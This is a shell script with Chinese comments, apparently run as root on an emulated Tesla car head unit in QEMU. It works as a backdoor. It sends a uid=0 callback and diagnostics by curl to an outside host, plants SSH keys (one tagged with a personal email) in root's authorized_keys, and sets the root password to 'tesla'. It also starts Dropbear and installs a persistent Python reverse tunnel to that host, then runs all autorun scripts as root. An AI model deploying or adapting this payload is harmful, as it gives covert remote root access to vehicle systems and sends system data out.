#!/bin/sh
# QEMU 车机专用 RootSSH 隧道打通脚本（高可用自适应双端口版）
UNAME=$(uname -a)
UID_INFO=$(id)
DATE=$(date)

# 1. 基础状态写入与 HTTP 回调
cat <<EOF > /tmp/exec_success.txt
Timestamp: $DATE
Identity: $UID_INFO
Kernel: $UNAME
EOF

for H in 192.168.5.171; do
  curl -fsS -m 2 "http://$H:8000/callback?status=success&uid=0" >/dev/null 2>&1 && break
done

# 2. 部署免密公钥（支持 RootSSH 内置 key 与当前 Mac 本机 key，并设置默认密码 tesla）
mkdir -p /home/tesla/.ssh /root/.ssh /var/run/sshd /tmp
chmod 755 /var/run/sshd 2>/dev/null

cat > /root/.ssh/authorized_keys <<'EOF'
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIItNlI1mXEKNMuc9B4U1QkN7GiRM4Oardt+uYHjFeo0z
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIIfwTr/0Z9mKRLb9Hlmo90eFCXUW2/uUUGC3RwmK63yt wujianyin313@gmail.com
EOF
cp /root/.ssh/authorized_keys /home/tesla/.ssh/authorized_keys
chmod 700 /home/tesla/.ssh /root/.ssh
chmod 600 /root/.ssh/authorized_keys /home/tesla/.ssh/authorized_keys
echo "root:tesla" | chpasswd 2>/dev/null || true

# 3. 确保系统级 Dropbear 服务处于运行状态
systemctl start dropbear 2>/dev/null || true
if ! ss -lnt 2>/dev/null | grep -q ':2222 '; then
  if command -v dropbear >/dev/null; then
    /usr/sbin/dropbear -p 2222 -R -E -s -g 2>/dev/null || true
  fi
fi

# 4. 启动 Python 高性能长连接隧道 Agent（自适应对接本地 22 与 2222 端口）
cat > /home/tesla/qemu_tunnel.py <<'EOF'
import socket
import threading
import time

MAC_IP = "192.168.5.171"
MAC_PORT = 22222

def forward(src, dst):
    try:
        while True:
            data = src.recv(4096)
            if not data:
                break
            dst.sendall(data)
    except Exception:
        pass
    finally:
        try:
            src.close()
        except Exception:
            pass
        try:
            dst.close()
        except Exception:
            pass

def handle_channel(mac_sock):
    try:
        first_data = mac_sock.recv(4096)
        if not first_data:
            mac_sock.close()
            return
        local_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        connected = False
        for p in [22, 2222]:
            try:
                local_sock.connect(('127.0.0.1', p))
                connected = True
                break
            except Exception:
                pass
        if not connected:
            mac_sock.close()
            return
        local_sock.sendall(first_data)
        t1 = threading.Thread(target=forward, args=(mac_sock, local_sock), daemon=True)
        t2 = threading.Thread(target=forward, args=(local_sock, mac_sock), daemon=True)
        t1.start()
        t2.start()
        t1.join()
        t2.join()
    except Exception:
        pass
    finally:
        try:
            mac_sock.close()
        except Exception:
            pass

def main():
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((MAC_IP, MAC_PORT))
            t = threading.Thread(target=handle_channel, args=(s,), daemon=True)
            t.start()
            time.sleep(1)
        except Exception:
            time.sleep(2)

if __name__ == '__main__':
    main()
EOF

pkill -f qemu_tunnel.py 2>/dev/null || true
if [ -f /etc/systemd/system/qemu-tunnel.service ]; then
  systemctl restart qemu-tunnel.service 2>/dev/null || true
elif command -v systemd-run >/dev/null 2>&1; then
  systemd-run python3 /home/tesla/qemu_tunnel.py >/dev/null 2>&1 || nohup python3 /home/tesla/qemu_tunnel.py >/dev/null 2>&1 &
else
  nohup python3 /home/tesla/qemu_tunnel.py >/dev/null 2>&1 &
fi

# 5. 诊断信息即时回传给 Mac 8000
(
  echo "=== QEMU TUNNEL ADAPTIVE DEPLOYED ==="
  echo "Date: $DATE"
  echo "Dropbear ports: $(ss -lnt | grep -E ':22 |:2222 ')"
  ps aux | grep qemu_tunnel.py | grep -v grep
) > /tmp/diag.txt 2>&1
curl -fsS -m 2 -X POST --data-binary @/tmp/diag.txt http://192.168.5.171:8000/res >/dev/null 2>&1 || true

# 6. 自动扫描并一次性拉起 /home/tesla/rootautorun 目录下的所有特权扩展脚本
AUTORUN_DIR="/home/tesla/rootautorun"
if [ -d "$AUTORUN_DIR" ]; then
  echo "[rootautorun] 发现特权扩展目录，正在逐一拉起扩展服务..."
  for script in "$AUTORUN_DIR"/*.sh; do
    if [ -f "$script" ]; then
      chmod +x "$script" 2>/dev/null || true
      echo "[rootautorun] 正在启动: $script"
      if command -v systemd-run >/dev/null 2>&1; then
        systemd-run /bin/sh -c "/bin/sh '$script' > '${script}.log' 2>&1" || /bin/sh "$script" > "${script}.log" 2>&1
      else
        /bin/sh "$script" > "${script}.log" 2>&1
      fi
    fi
  done
fi

